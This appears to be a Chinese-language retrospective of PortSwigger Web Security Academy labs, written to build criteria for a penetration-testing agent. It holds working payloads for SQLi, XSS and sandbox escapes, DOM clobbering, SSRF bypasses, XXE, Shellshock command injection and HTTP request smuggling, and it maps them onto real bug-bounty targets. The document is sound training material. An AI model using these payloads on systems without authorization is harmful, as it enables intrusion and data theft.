# 00 · 靶场训练总复盘（P1–P16 + 2 个未结项）

> 范围：本轮 PortSwigger Web Security Academy 实战，共 **16 关通关 + 2 关未结**。
> 目的：把"打过"变成"可复用判据"，再把判据变成 Agent 的检查项。
> 单关细节在各 `Mystery-*` / `XSS-*` / `XXE-*` / `SSRF-*` / `SM-*` 文件里，本文只做横向提炼。

---

## 一、总表

| # | Lab | 类型 | 关键手法 | 决定性判据 | 成本 | 结果 |
|---|---|---|---|---|---|---|
| P1 | SQLi WHERE 检索隐藏数据 | SQLi | `Gifts'--` 基线扰动 | 结果数从 3→4 | 3 请求 | ✅ |
| P2 | H2 请求隧道绕过访问控制 | 请求走私 | 头名 CRLF → 泄露 `X-SSL-*`/`X-FRONTEND-KEY` → HEAD 隧道 | `504 connecting to abc`；隧道内 `HTTP/1.1 200 OK` | 6 请求 | ✅ |
| P3 | CSRF 令牌绑非会话 Cookie | CSRF | 自签 `(csrfKey, token)` + `?search=` 注入 `Set-Cookie` | 换 csrfKey 复用旧 token → `400 Invalid CSRF token` | 3 请求 | ✅ |
| P4 | URL 鉴权绕过 | 访问控制 | `X-Original-URL: /admin` | `GET /` + 头 → 200 后台；query 放头里 → `400 Missing parameter` | 4 请求 | ✅ |
| P5 | 方法级鉴权绕过 | 访问控制 | `POST /admin-roles` → `GET /admin-roles?...` | POST 401 / GET 302 | 2 请求 | ✅ |
| P6 | 多步流程单步缺失 | 访问控制 | 直接打第二步 `confirmed=true` | 第一步 401 / 第二步 302 | 1 请求 | ✅ |
| P7 | Referer 做鉴权 | 访问控制 | 补 `Referer: https://LAB/admin` | 无头 401 / 带头 302 | 3 请求 | ✅ |
| P8 | AngularJS 沙箱逃逸 + CSP | XSS | `ng-focus` + `composedPath()` + `orderBy` | `ng-csp` 存在；payload 反射未转义 | 投递 3 秒 | ✅ |
| P9 | 事件处理器与 href 被过滤 | XSS | `<svg><a><animate attributeName=href values=javascript:…>` | `Tag is not allowed` vs `Attribute is not allowed` | 1 请求 | ✅ |
| P10 | JavaScript URL 字符限制 | XSS | `'},x=x=>{throw/**/onerror=alert,1337},toString=x,window+''` | 服务端 URL 编码后浏览器仍解码执行 | 1 请求 | ✅ |
| P11 | HTMLJanitor 属性遮蔽 | DOM Clobbering | `<form id=x tabindex=0 onfocus=print()><input id=attributes>` | `form.attributes.length` → undefined | 投递 3 秒 | ✅ |
| P12 | 全局变量遮蔽 + `cid:` | DOM Clobbering | 两个 `id=defaultAvatar` + `name=avatar` + `href="cid:&quot;onerror=…"` | DOMPurify 放行 `cid:` 且不编码引号 | 投递 3 秒 | ✅ |
| P13 | 复用本地 DTD | XXE | `docbookx.dtd` 重定义 `ISOamso` | `FileNotFoundException: /nonexistent/root:x:0:0…` | 1 请求 | ✅ |
| P14 | Blind SSRF + Shellshock | SSRF | 扫 `192.168.0.1-254` + UA 载荷让内网机自提交答案 | 248/254 返回 200 → Solved | ~20 秒 | ✅ |
| P15 | 白名单 SSRF | SSRF | `http://localhost:80%2523@stock.weliketoshop.net/admin/delete?username=carlos` | `/admin` 200 → delete 302 | 5 请求 | ✅ |
| P16 | 走私 → 缓存投毒 | 请求走私 | CL.TE 走私 + 同连接管道化 `tracking.js` | 新连接请求 `tracking.js` 返回 302 到 exploit | 16 轮 | ✅ |
| — | AngularJS 沙箱逃逸（without strings） | XSS | 官方 payload `charAt=[].join` | — | 探针 10+ 次 | ❌ 未结 |
| — | 0.CL 请求走私 | 请求走私 | `Content-Length : N` 死锁 + 早响应 gadget | desync 确认（20/236 拿到 JS 响应），投递未成 | ~2200 次 | ❌ 未结 |

---

## 二、六条横向判据（本轮最有价值的部分）

### 判据 1：先摸"过滤粒度"，再决定 payload 家族

| 报错/现象 | 过滤发生在 | 打法 |
|---|---|---|
| `Tag is not allowed` | 标签白名单 | 换标签（svg/a/animate/text） |
| `Attribute is not allowed` | 属性黑名单 | 把属性降级成**字符串值**（`animate attributeName=href`） |
| 引号被转成 `&apos;` | 输入实体化 | 走框架表达式（Angular）或协议（`cid:`） |
| 空格被过滤 | 字符级 | `/**/`、`//\n`、`%09` |
| `#` 被过滤 | 字符级 | 双重编码 `%2523`，让解码次数错位 |

**规则**：同一类"CRLF 注入"在 h2 里，头名的通路和头值的通路是**两条独立通道**（值注入被 `RST_STREAM`，名注入可用）。不要因为一条被拒就判定整类不可用。

### 判据 2：鉴权失效的本质是"输入来源错了"

| Lab | 鉴权判定的输入 | 为什么错 |
|---|---|---|
| P4 URL 覆盖 | 请求行 path | 后端路由用 `X-Original-URL` |
| P5 方法级 | `(path, method)` | 路由接受所有方法 |
| P6 多步流程 | 第一步 | 终态靠客户端 `confirmed=true` |
| P7 Referer | `Referer` 头 | 客户端可写 |

**规则**：看到 401/403，先问"它在看什么字段"，再问"我在带什么"。把路径搬到头部、把方法换掉、把状态位补上、把来源头补齐 —— 四个方向轮流试。

### 判据 3：数据出口优先"回连业务系统"，而不是外带

P14 里 webhook.site / dnslog.cn 全部 0 命中（平台只放行 Collaborator）。最终解法不是"把 `whoami` 带出来"，而是让内网机 `curl -d "answer=$(whoami)" /submitSolution` —— **把数据送回业务系统**。

**规则**：外带被墙时，先找业务自身有没有"可写可读"的面（评论、工单、判分接口、导出任务），让目标自己写进去。

### 判据 4：编码层数必须对齐

- P15：Burp 里写 `%2523` 是两层；`requests` 的 `data={}` 会再压一层 → `%25252523`，直接失效。必须发裸 body。
- P2：h2 头名注入不需要 URL 编码，但 `%3d` 是为了避免被 query 分隔符切开。
- P10：服务端把 query 重新 URL 编码，浏览器执行 `javascript:` 前又解码一次 —— 编码反而成了通道。

**规则**：每加一层工具，就数一次"谁在编码、谁在解码"。

### 判据 5：异步渲染 / 连接复用决定"第二发什么时候打"

| 场景 | 现象 | 结论 |
|---|---|---|
| P11 Janitor | 评论服务端不渲染，`loadComments()` 异步拉取 | 投递页要 `setTimeout` 等渲染 |
| P16 缓存投毒 | 走私 302 必须归到 `tracking.js` 名下 | 必须**同连接管道化**，分两次发无效 |
| 0.CL | 投毒后要等下一次请求复用后端连接 | 裸 socket 控不到池，需要 Turbo Intruder |

### 判据 6：判定"成功"要唯一、可观察，不能只看状态码

- P5/P7：302 本身不算成功，要看后台面板出现 `wiener (ADMIN)`。
- P4：不存在用户也返回 302，必须回到"列表里 carlos 消失"。
- P13：200 不算成功，要看到 `root:x:0:0:`。
- P16：`tracking.js` 返回 302 且 `Location` 指向 exploit 才算缓存被污染。

---

## 三、六类失败模式（写进 Agent 的禁止清单）

| # | 失败模式 | 本轮实例 | 规则 |
|---|---|---|---|
| 1 | **先投递、后自证** | P3/P8：没先验证机制就投递，失败时无法区分"机制不对"还是"投递失败" | 任何 exploit 先本地自证（反射/机制/编码），再投递 |
| 2 | **工具自动编码破坏 payload** | P15 `%2523` 被压成三层 | 打点用裸 body / `--data-binary`，关掉自动 CL 与编码 |
| 3 | **把 302/200 当成功** | P4/P5 早期误判 | 判定必须绑"业务副作用" |
| 4 | **单发 vs 管道化搞错** | P16 首版单独发 POST，302 被 POST 吃掉 | 涉及"响应归属"的攻击必须同连接 |
| 5 | **浏览器/实现差异** | P11/P12 官方注明 Firefox 不成立；P8 的 `charAt` 在 1.4.4 上自伤 | 记录 lab 的浏览器要求；换内核前先改判据 |
| 6 | **过度攻击打挂目标** | 0.CL 2200 次请求把前端连接池打满（20 次采样全超时） | 高频攻击要有并发上限与熔断，先估算连接成本 |

---

## 四、工具资产

| 文件 | 作用 | 来源 lab |
|---|---|---|
| `tools/h2raw.py` | 手搓 HTTP/2 帧 + 直接 HPACK，支持头名 CRLF、多 stream | P2 |
| `tools/cdp_hit.js` | headless Edge + CDP：加载 URL、接管 dialog、打 console/异常 | P8/P9 |
| `tools/cdp_eval.js` | 在真实页面上下文执行探针（本次定位 `charAt`/`isecfn`/scope 全靠它） | P8 未结项 |
| `tools/recon.py` | 被动枚举 → 范围过滤 → 探活 → 爬 → JS 提接口 → surface.md | 基础 |
| `tools/scope_guard.py` | 本地范围规则校验（路径规则报错） | 合规 |
| `runs/_data/m*.py` | 每关的复现脚本（m2…m18） | 全部 |

**规律**：每次卡住，最后都是"加一个探针"解决 —— 探针比 payload 值钱。

---

## 五、两个未结项（恢复条件写死）

### 未结 1：AngularJS sandbox escape without strings

- **已证**：`ng-csp` 下 Angular 走解释器；`$parse` 编译产物里标识符解析为 `s.alert`；`scope.alert` / `$root.alert` 均为 `undefined`；`.constructor` 链被 `$parse:isecfn` 拦截；官方 payload 的 `charAt=[].join` 会同时把 Angular lexer 打崩（`Invalid left-hand side in assignment`）。
- **未证**：是否存在不依赖 `Function`/`window` 的第三条执行路径。
- **恢复条件**：拿到一个 `charAt` 覆写后 lexer 仍正常的 Angular 1.4.4 环境（或官方更新 payload），用 `cdp_eval.js` 跑「编译产物 + `$parse` 健康度」两组探针复验。

### 未结 2：0.CL 请求走私

- **已证**：`Content-Length : N`（冒号前空格）→ 前端忽略、后端认账；早响应 gadget `/resources/images/blog.svg` 可用；管道化发送后 **20/236 次**拿到本应属于下一个请求的 `labHeader.js` 响应（desync 成立）。
- **未证**：队列里的残留能否投递给"下一个客户端请求"（跨连接探测 0/6，自建 victim 请求也拿不到）。
- **恢复条件**：用 Burp Turbo Intruder 跑官方 `0cl-exploit` 脚本（参数已在 `runs/_data/m17_0cl.py` 顶部常量里算好），或找到能保持后端连接在池中的发送方式。

---

## 六、迁移到真实 SRC 的映射

| 靶场判据 | 真实场景对应 | 首个动作 |
|---|---|---|
| 过滤粒度（P9/P10） | WAF / 富文本白名单 / 前端 sanitizer | 先发三类探测：标签、属性、协议 |
| 响应归属（P16） | CDN 缓存、反代缓存、Next.js 缓存 | 找 cacheable 静态资源 + 可走私的 302 |
| 鉴权输入来源（P4–P7） | 网关 + 老框架、灰度头、内网信任头 | 换 verb / 换 header / 补状态位 |
| 数据出口（P14） | 内网 SSRF、云元数据、盲打 | 先找"业务可写可读面"当回连通道 |
| 编码层数（P15） | WAF 双重解码、代理重写 | 数清编码层，再决定 `%25` 用几层 |
| DOM 遮蔽（P11/P12） | 客户端 sanitizer、CSRF token 依赖 DOM | 看 sanitizer 依赖哪些 DOM 属性/协议 |

---

## 七、下一步（与 `05-计划/研究体系总规划.md` 衔接）

1. 把上面的"判据"落成 **`03-打法/判据速查表.md`**（现象 → 判据 → 下一步），Agent 直接查表。
2. 用 WSTG 的 11 个测试域做**覆盖矩阵**，把本轮的 16 关填进去，标出还没打过的域（配置/部署、API、业务逻辑、WebSocket…）。
3. 两个未结项进 **benchmark 的"已知难题"集**，作为 Agent 能力的上限测试。
